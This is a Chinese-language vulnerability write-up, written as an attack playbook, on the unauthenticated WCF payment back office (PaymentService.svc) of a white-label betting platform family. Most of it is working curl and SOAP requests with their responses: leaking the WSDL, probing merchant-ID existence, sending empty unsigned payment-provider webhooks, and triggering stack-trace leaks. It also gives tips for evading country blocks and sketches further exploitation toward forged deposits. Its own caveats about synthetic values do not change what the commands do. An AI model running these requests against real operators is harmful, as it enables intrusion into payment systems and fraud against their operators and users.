# PremieBet 系白标 payment-bo（IIS/WCF）PaymentService.svc 零凭据暴露

## 结论
WCF 支付后台服务 `https://<operator>.com/Services/PaymentService.svc` 完全没有入口鉴权：
- `?wsdl` 匿名 200，返回完整契约（实测 312,859 字节，190 个 `soap:operation`，覆盖 70+ PSP 的 payin/payout 回调、提现审批、GetPendingWithdrawals / GetPaymentFile / Pay / Authorize 等资金与后台管理操作）；
- `soap:address` 给出三个端点：`/Services/PaymentService.svc/basic`、`/net`、`/ws`；
- 直接 POST SOAP 到 `/basic`，不带任何 Cookie / Authorization / API Key 即进入 BL 业务层；
- 无统一 401/403 门禁层；同主机任意非 `/Services` 路径返回 IIS 404（1245 字节），可作"响应来自真实 WCF 应用"的对照。

## 指纹与识别要点
- 容器：IIS + WCF，SOAP 1.1（`Content-Type: text/xml`）+ `SOAPAction: "http://tempuri.org/IPaymentService/<Op>"`。
- 内部命名空间：
  - 实体：`Seavus.F1.BO.Domain.Entities.Payment`
  - 业务层：`Seavus.F1.BO.BL.*`，实例出现 `PaymentIqManagementService`（对接 PaymentIQ）。
- Fault code：`a:InternalServiceFault`（`http://schemas.microsoft.com/net/2005/12/windowscommunicationfoundation/dispatcher`）。
- 响应带 `Client`/`Service` 双 WSDL 结构，`soap12:operation` 计数约为 `soap:operation` 的 2 倍。

## 前置条件
1. 目标暴露 `payment-bo.<operator-domain>`（或同族支付后台 vhost）的 IIS/WCF 服务；
2. 前置 AWS CloudFront 时偶发国家封锁：403 + 约 986 字节 country-block 页，换出口 IP 重试即可；本机有系统代理时必须 `--noproxy '*'`；
3. 不需要任何凭据。全程只使用合成值（如 `ARTEX-NONEXIST`），不提交真实订单/资金操作。

## 请求与判据

### 1) 契约泄露
```bash
H=payment-bo.example.com
curl -sk --noproxy '*' -o wsdl.xml -w '%{http_code} %{size_download}\n' "https://$H/Services/PaymentService.svc?wsdl"
grep -o 'soap:operation' wsdl.xml | wc -l        # 190
grep -o 'operation name="[^"]*"' wsdl.xml | sort -u > ops.txt
```
判据：200 + 数十万字节 XML + `soap:address location="http://<H>/Services/PaymentService.svc/basic"`。
实测操作名单（节选，全部来自 wsdl）：
```
BridgerPayCallback, PixPaymentPayInWebhook, SafeChargeDepositCallback, PaystackWebhook,
WovenWebhook, OrangeMoneyNotification, TolaNotificationCallback, GetAirtelCongoCallback,
OPayWebhook, OPayCheckoutWebhook, WebCheckoutWebhook, RiskWebhookHandler, OpenPayWebhook,
Pay, Authorize, GetUser, VerifyUser, GetPendingWithdrawals, GetPaymentFile,
OPayCollectionPaymentUpdateRequest, FirstbankCollectionPaymentUpdateRequest,
ALATCollectionPaymentNotificationRequest, ...
```

### 2) 零凭据进业务层（商家 ID 存在性 oracle）
```bash
curl -sk --noproxy '*' -w '\n%{http_code}\n' "https://$H/Services/PaymentService.svc/basic" \
 -H 'Content-Type: text/xml; charset=utf-8' \
 -H 'SOAPAction: "http://tempuri.org/IPaymentService/GetUser"' \
 --data-binary '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/"><soapenv:Body><tem:GetUser><tem:merchantID>ARTEX-NONEXIST</tem:merchantID><tem:merchantPassword>ARTEX-NONEXIST</tem:merchantPassword><tem:accountID>ARTEX-NONEXIST</tem:accountID></tem:GetUser></soapenv:Body></soapenv:Envelope>'
```
实测回显（HTTP 200，458 字节）：
```xml
<GetUserResult>
  <a:AccountID>ARTEX-NONEXIST</a:AccountID><a:Customer/>
  <a:Result>notOk</a:Result>
  <a:ResutDesc>Merchant ID is not valid</a:ResutDesc>
</GetUserResult>
```
`Result=notOk` + `Merchant ID is not valid` 说明已过 WCF 层、进入 BL 校验逻辑 —— 换真实/猜测的 merchantID 可做存在性 oracle（注意：别用真实商家凭据轰炸，节流 ≥1~2s）。

### 3) 回调入口无验签 / 无鉴权
```bash
curl -sk --noproxy '*' -w '\n%{http_code}\n' "https://$H/Services/PaymentService.svc/basic" \
 -H 'Content-Type: text/xml; charset=utf-8' \
 -H 'SOAPAction: "http://tempuri.org/IPaymentService/PixPaymentPayInWebhook"' \
 --data-binary '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/"><soapenv:Body><tem:PixPaymentPayInWebhook/></soapenv:Body></soapenv:Envelope>'
```
实测：HTTP 200 + `<PixPaymentPayInWebhookResult>OK</PixPaymentPayInWebhookResult>`（250 字节）。
即：空载荷、无签名、无通道密钥，回调处理器照样返回 OK —— 入口没有验签。真正的校验发生在更下层（部分通道另外查 API Key），因此**不能单凭 200 OK 断言可伪造入账**，需按通道逐个看下层是否回 `Invalid API Key`。

### 4) 空载荷回调矩阵（实测结果，可作通道级鉴权地图）
| 操作 | 空信封结果 |
|---|---|
| `PixPaymentPayInWebhook` | 200 `OK` |
| `OPayWebhook` / `OPayCheckoutWebhook` / `WebCheckoutWebhook` | 200 `T0s=`（Base64("OK")） |
| `RiskWebhookHandler` | 200 `true` |
| `PaystackWebhook` / `WovenWebhook` / `OrangeMoneyNotification` / `TolaNotificationCallback` / `GetAirtelCongoCallback` | 500 NullReference，回显堆栈 |
| `OpenPayWebhook` | 401 `notOK`（该通道有校验，作阴性对照） |
| `OPayCollectionPaymentUpdateRequest` / `FirstbankCollectionPaymentUpdateRequest` / `ALATCollectionPaymentNotificationRequest` | 400 `Invalid API Key`（入口无鉴权但下层校验通道密钥） |

判读：出现 200/400/500 都说明已到达业务层；出现 401（如 OpenPay）才代表该通道在入口有校验。**全部响应的共同点是没有任何请求带过认证头。**

### 5) 异常回显内部类与调用栈
```bash
curl -sk --noproxy '*' -w '\n%{http_code}\n' "https://$H/Services/PaymentService.svc/basic" \
 -H 'Content-Type: text/xml; charset=utf-8' \
 -H 'SOAPAction: "http://tempuri.org/IPaymentService/VerifyUser"' \
 --data-binary '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/"><soapenv:Body><tem:VerifyUser/></soapenv:Body></soapenv:Envelope>'
```
实测：HTTP 500（2134 字节）
```xml
<faultcode>a:InternalServiceFault</faultcode>
<faultstring>Object reference not set to an instance of an object.</faultstring>
<StackTrace>   at Seavus.F1.BO.BL.PaymentIqManagementService.VerifyUser(VerifyUserRequest request, HttpStatusCode ...</StackTrace>
```
价值：泄露内部命名空间/类名/方法签名，为后续审计与构造合法请求模型提供依据。

## 失败时的常见原因
- **403 + 986 字节**：CloudFront 国家封锁页，换出口 IP；不是修复。
- **403 + 20 字节**：网关 Origin/Referer 白名单，去掉非目标域 Origin。
- **404 1245 字节**：打错路径（如漏了 `/Services` 或大小写不一致，IIS 路径大小写不敏感但 `.svc` 后缀必须对）。
- **415 / 400 `Cannot process the message`**：`Content-Type` 不是 `text/xml; charset=utf-8`，或 `SOAPAction` 双引号/操作名写错。
- **500 且 faultstring 为 `The message with Action '' cannot be processed`**：SOAPAction 头缺失（WCF 需要显式 Action）。
- **返回 `.svc` 源码或 404**：目标未启用 WCF 或已加 `[Authorize]`/IP 白名单 —— 这时先确认 `?wsdl` 是否 200，再判断。
- 本机挂 mitmproxy/系统代理时全部失败：加 `--noproxy '*'` 或 `curl -x ''`。

## 影响面与后续利用方向
- 契约本身即情报：190 个操作等于支付后台的能力地图（提现审批、支付文件、PSP 回调、退款/授权）。
- `GetPendingWithdrawals` / `GetPaymentFile` / `Pay` / `Authorize` 等操作若同样无入口鉴权，需逐个用合成参数验证其下层校验（严禁真实资金操作）。
- 回调入口无验签的通道（Pix/OPay/WebCheckout）在能构造合法载荷时具备伪造入账的理论路径 —— 必须先拿到该通道的字段模型（从 WSDL element 定义推断），且只能在自己控制的测试订单上验证。
- 信息泄露部分（堆栈 + 类名）可直接用于反推内部依赖（PaymentIQ）与后续审计。

## 注意
只使用合成 merchantID / 订单号（如 `ARTEX-NONEXIST`）；不对生产订单、真实用户、真实资金做任何写操作。